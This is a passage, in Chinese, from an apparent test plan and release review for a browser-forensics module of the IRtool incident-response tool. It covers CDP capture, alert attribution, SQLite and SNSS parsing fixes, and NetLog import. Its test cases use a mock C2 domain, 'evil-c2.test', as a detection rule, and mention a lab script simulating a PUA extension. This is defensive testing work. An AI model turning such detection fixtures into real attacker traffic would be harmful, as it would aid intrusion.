| 步骤 | 操作 | 预期结果（验收标准） |
|---|---|---|
| 4.1 扩展 SW 后台流量抓取 | 启动调试浏览器，加载 `test-pua-ext`，开启 IRtool CDP 抓包 | 15 秒内抓到 `from-ext-sw`，归因状态为 `Confirmed (high-confidence)`，准确标识 `extension_id` 与 `target_type=service_worker` |
| 4.2 跨站 OOPIF 与 JS 调用栈 | 调试浏览器打开 `benign-forum.test:18080/post` | 抓到 `from-iframe`（验证 OOPIF `iframe` target 已 AutoAttach），且 `initiator.stack` 保留触发该 `fetch` 的 JS 文件与行号 |
| 4.3 时间窗匹配与域名过滤 | 验证 `CdpRequest.wallTime` 与系统时间戳对齐；设置 `watch_targets = ["evil-c2.test"]` | 时间差 `< 1s`；开启过滤后不再被正常静态资源刷屏 |

#### Case 5：系统告警 → 浏览器自动归因联动验证（修复 P0-6 后必过）

| 步骤 | 操作 | 预期结果（验收标准） |
|---|---|---|
| 5.1 域名规则告警联动 | 在监控规则中添加域名规则 `evil-c2.test`，开启网络监控 + Pcap，用 Edge 访问 `https://evil-c2.test` | `network.rs` 实时刷新 `browser_ip_index` → `pcap.rs` 命中 SNI 告警并反查到 `msedge.exe` PID → 发布 `BrowserMaliciousConnection` → 浏览器取证页自动触发归因 |
| 5.2 IP 规则告警联动 | 添加 IP 规则（无域名），用 Edge 连接该 IP | 不因 `domain` 为空被静默丢弃，按 IP + 时间窗正常产出 `EvidenceObject` |

---

## 5. Release 前决策建议与优先修复路线

当前状态下，**不建议在未修复 P0 的情况下直接宣称浏览器取证模块可用就发 Release**——因为用户拿到便携版 ZIP 后，**Helper Extension 安装必报错、即使手动装好也永远显示“扩展未连接”、当前标签页解析必失败、历史导航链必为空、浏览器运行时读 History 极易 `SQLITE_BUSY` 静默返回空、自动告警联动在域名规则下永不触发**。

### 推荐分两步推进：

1. **阶段 A（Release 阻断修复 — 已完成并实测验证 ✅）**：
   - 修复 **P0-1 ~ P0-7**：补上 egui NMH 轮询、修正便携版打包与 NMH 注册脚本、按 Chromium `base::Pickle` 重写 SNSS 解析并处理运行中浏览器 `os error 32` 独占锁自动回退上一 `Session_*` 快照、修复 `visits` SQL（`external_referrer_url` 动态探测）与 `transition` 枚举、修复 `sqlite.rs` 锁探针 + WAL 前置复制 + `Drop` 句柄先关闭 + 原子序号防并发冲突、打通 `browser_ip_index` 全量刷新与 IP 告警回退、修正 CDP `wallTime` 与 `Target.targetInfoChanged`。
   - 修复 **P1-1 / P1-3 / P2-1~P2-5**：Helper Extension 补齐 `"tabs"` 权限与 `tabCache`（`tabId` / Tab URL & Title / `frameId` / `documentUrl` / `onBeforeRedirect` 重定向链 / `onResponseStarted.ip` / 放行 `ws://` & `wss://`）；扩展清单补齐外部未打包/侧载扩展、`location` 枚举映射、大小写不敏感 i18n 名称解析（实测暴露并修复了 `messages.json` 驼峰键名如 `extName`/`appName` 查不到的问题）、MV2 host pattern 与**扩展目录源码静态域名检索**。
   - **实测验证结果**（本机真实运行中的 Edge + Chrome 多 Profile）：
     - `irtool-browser-forensics`（168 单测 + 4 集成测试）：真实 Edge/Chrome 全部 5 个 Profile 的 SNSS `Session_*` 恢复 `errors=0`，运行中锁定库 `History` / `Downloads` 正常读取，全部 `__MSG_*__` 扩展名正确解析，侧载扩展命中 `side_loaded`。
     - `irtool-cdp` / `irtool-native-messaging` / `irtool-service` / `irtool-egui`（`p6_browser_forensics_page`）全部通过，`cargo clippy -- -D warnings` 零警告。
   - 本地可复用靶场脚本：[scripts/test-browser-forensics-lab.py](../../scripts/test-browser-forensics-lab.py)（含评论区 `<img>` + `dns-prefetch` + 跨站 OOPIF `<iframe>` + 302 跳转链 + 零 `host_permissions` 模拟 PUA 扩展）。

2. **阶段 B（进阶取证能力 — 已完成并验证 ✅）**：
   - **扩展目录 JS/JSON 静态域名检索**：已集成至 `permission_matcher.rs`（`source_domain_match` 最高优先级置顶）；
   - **Chromium NetLog（`edge://net-export` / `chrome://net-export`）离线 JSON 解析器 + UI「导入 NetLog」入口**：新增 `irtool-browser-forensics::netlog` 与 `BrowserForensicsService::analyze_netlog`，自动反转 `logEventTypes`/`logSourceType`、兼容尾部截断、解析 DoH（`secure: true`）、投机 `dns-prefetch`（`is_speculative: true`）、30x 重定向链、服务端 IP 及 `chrome-extension://<id>` 来源（自动关联扩展清单友好名），一键导入上下文归因事件流；
   - **Windows Named Pipe 全双工直连通道**：`\\.\pipe\irtool-attribution-v1` 配置跨完整性级别 SDDL（`D:(A;;GRGW;;;AU)S:(ML;;NW;;;ME)`），彻底消除 `attr-queue.jsonl` 截断竞态与跨 UAC 账号 `%TEMP%` 错位；`IRtool.exe` 离线时管道即消失，NMH 毫秒级退出，根治 Helper Extension Self-Cleanup 误判在线问题；
   - **CDP `Target.setAutoAttach` + JS CallStack 透出**：启用 `Target.setAutoAttach({ autoAttach: true, waitForDebuggerOnStart: false, flatten: true })` 与 `Target.attachedToTarget` 处理，同步捕获新生成的 OOPIF/SW/Worker，并提取前 3 帧 JS 调用栈（`fn @ url:line`）透出到事件流悬停详情。
